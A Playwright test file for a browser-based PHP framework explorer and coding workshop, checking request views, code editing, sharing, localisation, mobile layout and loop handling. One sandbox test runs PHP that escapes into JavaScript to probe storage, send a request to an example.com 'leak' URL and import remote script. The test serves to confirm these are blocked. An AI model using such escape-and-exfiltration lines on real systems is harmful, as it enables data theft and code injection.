import { expect, test } from '@playwright/test';
import { readdirSync, readFileSync } from 'node:fs';

const solution = (lesson) => readFileSync(new URL(`../../workshop/${lesson}/solution.php`, import.meta.url), 'utf8');
const inside = (page) => page.frameLocator('#result');

/** Replaces the whole document in an editor. */
async function write(page, editor, text) {
  await page.locator(`${editor} .cm-content`).click();
  await page.keyboard.press('ControlOrMeta+a');
  await page.locator(`${editor} .cm-content`).fill(text);
}

test.beforeEach(({ page }) => {
  page.on('pageerror', (error) => { throw error; });
});

test('shows the inside of a request and keeps the database', async ({ page }) => {
  await page.goto('./');
  await expect(page.locator('#answer')).toHaveText('HTTP 200');
  await expect(inside(page).getByText('SampleViewController::index()')).toBeVisible();
  await expect(inside(page).getByText('3 × A changed template is translated to PHP'), 'Each template is compiled once').toBeVisible();

  await page.getByRole('button', { name: /POST \/foobar/ }).click();
  await expect(page.locator('#answer')).toHaveText('HTTP 201');
  await expect(inside(page).getByText('INSERT INTO foo (message) VALUES (:p1)')).toBeVisible();

  await page.getByRole('button', { name: 'GET /foobar/1' }).click();
  await page.getByRole('tab', { name: 'Response' }).click();
  await expect(inside(page).getByText('"comment": "world"')).toBeVisible();
});

test('links and forms in a response send requests', async ({ page }) => {
  await page.goto('./');
  await page.getByRole('tab', { name: 'Response' }).click();
  await inside(page).getByLabel('foo message').fill('from the form');
  await inside(page).getByRole('button', { name: 'POST /foobar' }).click();
  await expect(page.locator('#answer')).toHaveText('HTTP 201');
  await page.getByRole('button', { name: 'GET /foo', exact: true }).click();
  await expect(inside(page).getByText('from the form')).toBeVisible();
});

test('runs changed code and explains mistakes in it', async ({ page }) => {
  await page.goto('./');
  await expect(page.locator('#answer')).toHaveText('HTTP 200');
  await page.getByLabel('File').selectOption('views/sample/index.tpl');
  await write(page, '#app-editor', '<h1>{{ strtoupper(\'changed\') }}</h1>');
  await page.getByRole('tab', { name: 'Response' }).click();
  await page.getByRole('button', { name: 'Send' }).click();
  await expect(inside(page).getByRole('heading', { name: 'CHANGED' })).toBeVisible();

  await write(page, '#app-editor', 'one\n{{ $unknown }}');
  await page.keyboard.press('ControlOrMeta+Enter');
  await expect(page.locator('#answer')).toHaveText('HTTP 500');
  await expect(inside(page).getByText('views/sample/index.tpl:2').first()).toBeVisible();

  await page.getByLabel('File').selectOption('src/routes.php');
  await write(page, '#app-editor', '<?php\nreturn (;');
  await page.getByRole('button', { name: 'Send' }).click();
  await expect(inside(page).getByText('src/routes.php:2')).toBeVisible();

  await page.getByRole('button', { name: 'Reset all' }).click();
  await expect(page.locator('#answer')).toHaveText('HTTP 200');
});

test('every lesson starts at step one and accepts its solution', async ({ page }) => {
  await page.goto('./#workshop');
  for (const lesson of readdirSync(new URL('../../workshop/', import.meta.url)).filter((name) => /^\d-/.test(name))) {
    await page.getByLabel('Lesson').selectOption(lesson);
    await expect(page.getByRole('heading', { name: /^Step 1 of/ })).toBeVisible();
    await write(page, '#lesson-editor', solution(lesson));
    await page.getByRole('button', { name: 'Check' }).click();
    await expect(page.getByRole('heading', { name: /^All \d steps pass$/ })).toBeVisible();
  }
  await page.reload();
  await expect(page.getByRole('heading', { name: 'All 6 steps pass' }), 'The code is still there').toBeVisible();
});

test('compares two runs of a request', async ({ page }) => {
  await page.goto('./');
  await expect(page.locator('#answer')).toHaveText('HTTP 200');
  await page.getByRole('tab', { name: 'Compare' }).click();
  await expect(page.locator('#changes')).toContainText('send the same request again');

  await page.getByLabel('File').selectOption('src/Application.php');
  const code = readFileSync(new URL('../../src/Application.php', import.meta.url), 'utf8').replaceAll('\r\n', '\n');
  await write(page, '#app-editor', code.replace('[SecurityHeaders::class, HandleErrors::class', '[HandleErrors::class'));
  await page.getByRole('button', { name: 'Send' }).click();
  await expect(page.locator('#changes')).toContainText('Steps that no longer run:');
  await expect(page.locator('#changes tr.gone').getByText('App\\Middleware\\SecurityHeaders').first()).toBeVisible();
  await expect(page.locator('#changes')).toContainText('The answer is the same.');
  await expect(page.locator('#changes')).toContainText('src/Application.php');
});

test('runs the framework with classes from the workshop', async ({ page }) => {
  await page.goto('./');
  await expect(page.locator('#parts')).toContainText('Finish a workshop lesson');
  await page.goto('./#workshop/2-pipeline');
  await write(page, '#lesson-editor', solution('2-pipeline'));
  await page.getByRole('button', { name: 'Check' }).click();
  await page.getByRole('button', { name: 'Run the framework with my pipeline' }).click();
  await expect(page.locator('#answer')).toHaveText('HTTP 200 · with your pipeline');
  await expect(inside(page).getByText('SampleViewController::index()')).toBeVisible();
  await page.getByRole('tab', { name: 'Compare' }).click();
  await expect(page.locator('#changes')).toContainText('Both runs took the same steps. The answer is the same.');

  // A mistake in my class changes what the framework does: the innermost layer now runs first.
  await page.goto('./#workshop/2-pipeline');
  await write(page, '#lesson-editor', solution('2-pipeline').replace('array_reverse($layers)', '$layers'));
  await page.getByRole('link', { name: 'X-ray' }).click();
  await page.getByRole('button', { name: 'Send' }).click();
  await expect(page.locator('#changes tr.added').first()).toBeVisible();
  await page.getByLabel('pipeline').uncheck();
  await expect(page.locator('#answer')).toHaveText('HTTP 200');
});

/** Clicks "Share" and returns the link that it copies. */
async function shareLink(page, button) {
  // Not every browser lets a test read the clipboard.
  await page.evaluate(() => { navigator.clipboard.writeText = async (link) => { window.copied = link; }; });
  await page.locator(button).click();
  await expect.poll(() => page.evaluate(() => window.copied)).toContain('#share=');
  return page.evaluate(() => window.copied);
}

test('changed framework code survives a reload and can be shared', async ({ page, browser, baseURL }) => {
  await page.goto('./');
  await page.getByLabel('File').selectOption('views/sample/index.tpl');
  await write(page, '#app-editor', '<h1>from a friend</h1>');
  await page.reload();
  await page.getByRole('tab', { name: 'Response' }).click();
  await expect(inside(page).getByRole('heading', { name: 'from a friend' })).toBeVisible();
  const link = await shareLink(page, '#share-xray');

  const other = await (await browser.newContext({ baseURL })).newPage();
  await other.goto(link);
  await expect(other.locator('#shared')).toContainText('views/sample/index.tpl');
  await expect(other.locator('#shared')).not.toContainText('replaces');
  await expect(other.locator('#xray')).toBeHidden();
  await other.getByRole('button', { name: 'Open and run' }).click();
  await other.getByRole('tab', { name: 'Response' }).click();
  await expect(inside(other).getByRole('heading', { name: 'from a friend' })).toBeVisible();
  expect(other.url()).not.toContain('share=');
  await other.context().close();
});

test('a shared solution asks before it replaces mine', async ({ page }) => {
  await page.goto('./#workshop/2-pipeline');
  await write(page, '#lesson-editor', solution('2-pipeline'));
  const link = await shareLink(page, '#share-workshop');
  await write(page, '#lesson-editor', '<?php // mine');

  await page.goto(link);
  await expect(page.locator('#shared')).toContainText('replaces the code you have');
  await page.getByRole('button', { name: 'No thanks' }).click();
  await expect(page.locator('#lesson-editor')).toContainText('// mine');
  await page.goto(link);
  await page.getByRole('button', { name: 'Open and run' }).click();
  await expect(page.getByRole('heading', { name: 'All 5 steps pass' })).toBeVisible();

  await page.goto('./#share=damaged');
  await expect(page.locator('#status')).toContainText('damaged');
});

test('PHP cannot reach the storage of the site or other servers', async ({ page }) => {
  const outside = [];
  await page.route('https://example.com/**', (route) => { outside.push(route.request().url()); return route.abort(); });
  await page.goto('./#workshop/2-pipeline');
  await write(page, '#lesson-editor', `<?php
echo 'origin ', vrzno_eval('self.origin'), '.';
echo vrzno_eval('(() => { try { indexedDB.open("x"); return "storage open"; } catch { return "storage closed"; } })()'), '.';
vrzno_eval('fetch("https://example.com/leak").catch(() => {}), import("https://example.com/leak.js").catch(() => {}), 1');
usleep(300000);`);
  await page.getByRole('button', { name: 'Check' }).click();
  await expect(page.locator('#feedback')).toContainText('origin null.storage closed.');
  await page.waitForTimeout(500);
  expect(outside).toEqual([]);
});

test('works in Korean', async ({ page }) => {
  await page.goto('./ko/');
  await expect(page.locator('#answer')).toHaveText('HTTP 200');
  await expect(inside(page).getByText('컨테이너가 객체를 줍니다')).toBeVisible();
  await page.getByRole('button', { name: /POST \/foobar/ }).click();
  await expect(page.locator('#answer')).toHaveText('HTTP 201');
  await expect(inside(page).getByText('데이터베이스에 SQL을 보냅니다')).toBeVisible();
  for (const link of await inside(page).getByRole('link', { name: '자세히' }).all()) {
    await expect(link).toHaveAttribute('href', /\/main\/docs\/ko\/\w+\.md$/);
  }
  // Nothing of the explanation is left in English.
  await expect(inside(page).getByText(/Read more|Each row|Answered|The |A /)).toHaveCount(0);

  await page.getByRole('link', { name: '워크숍', exact: true }).click();
  await expect(page.getByRole('heading', { name: '1/7단계: 클래스 이름으로 객체 만들기' })).toBeVisible();
  // Some Korean fonts show a backslash as a won sign.
  expect(await page.locator('#lesson-editor .cm-scroller').evaluate((node) => getComputedStyle(node).fontFamily)).toContain('Consolas');
  await page.getByRole('link', { name: 'English' }).click();
  await expect(page.getByRole('heading', { name: 'Step 1 of 7: Create an object from its class name' })).toBeVisible();
});

test('fits on a phone', async ({ browser, baseURL }) => {
  const page = await (await browser.newContext({ baseURL, viewport: { width: 360, height: 740 }, hasTouch: true })).newPage();
  for (const path of ['./', './ko/', './#workshop/1-container', './ko/#workshop/8-csrf']) {
    await page.goto(path);
    await expect(page.locator('#status')).toHaveText(/^(Ready|준비됨)$/);
    expect(await page.evaluate(() => document.documentElement.scrollWidth), path).toBeLessThanOrEqual(360);
  }
  // Safari on iOS zooms in on smaller text.
  for (const field of ['#lesson', '#lesson-editor .cm-editor']) {
    expect(await page.locator(field).evaluate((node) => parseFloat(getComputedStyle(node).fontSize))).toBeGreaterThanOrEqual(16);
  }
  await page.context().close();
});

test('an endless loop is stopped and the next check works', async ({ page }) => {
  await page.goto('./#workshop/2-pipeline');
  await expect(page.getByRole('heading', { name: /^Step 1 of/ })).toBeVisible();
  await write(page, '#lesson-editor', solution('2-pipeline').replace('$next = $handler;', 'while (true) {}'));
  await page.getByRole('button', { name: 'Check' }).click();
  await expect(page.locator('#feedback')).toContainText(/endless loop|Maximum execution time/);
  await page.getByRole('button', { name: 'Start over' }).click();
  await expect(page.getByRole('heading', { name: /^Step 1 of/ })).toBeVisible();
});
